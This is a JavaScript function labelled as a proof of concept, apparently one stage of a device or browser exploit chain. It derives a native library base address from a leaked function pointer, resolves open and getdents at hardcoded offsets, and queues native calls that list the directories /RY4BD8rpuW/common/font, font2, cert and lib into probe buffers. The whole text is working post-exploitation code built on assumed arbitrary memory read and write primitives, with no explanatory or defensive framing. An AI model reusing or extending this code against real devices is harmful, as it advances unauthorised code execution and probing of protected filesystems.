// List /RY4BD8rpuW/common/{font,font2,cert,lib}.
function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };
  const bufs = [malloc(0x1000), malloc(0x1000), malloc(0x1000), malloc(0x1000)];
  const open = S(0x1bed0), getdents = S(0x1d550);
  const windows = (tag, addr) => {
    const out = [];
    for (let i = 0; i < 12; i++) out.push({ tag: tag + '_' + i, addr: addr + i * 64, length: 64 });
    return out;
  };
  globalThis.PROBE_OUTPUTS = [
    ...windows('font', bufs[0]), ...windows('font2', bufs[1]),
    ...windows('cert', bufs[2]), ...windows('lib', bufs[3]),
  ];
  return [
    { address: open, args: [str('/RY4BD8rpuW/common/font'), 0, 0], tag: 'o_font' },
    { address: getdents, args: [5, bufs[0], 0x1000], tag: 'gd_font' },
    { address: open, args: [str('/RY4BD8rpuW/common/font2'), 0, 0], tag: 'o_font2' },
    { address: getdents, args: [8, bufs[1], 0x1000], tag: 'gd_font2' },
    { address: open, args: [str('/RY4BD8rpuW/common/cert'), 0, 0], tag: 'o_cert' },
    { address: getdents, args: [9, bufs[2], 0x1000], tag: 'gd_cert' },
    { address: open, args: [str('/RY4BD8rpuW/common/lib'), 0, 0], tag: 'o_lib' },
    { address: getdents, args: [10, bufs[3], 0x1000], tag: 'gd_lib' },
  ];
}
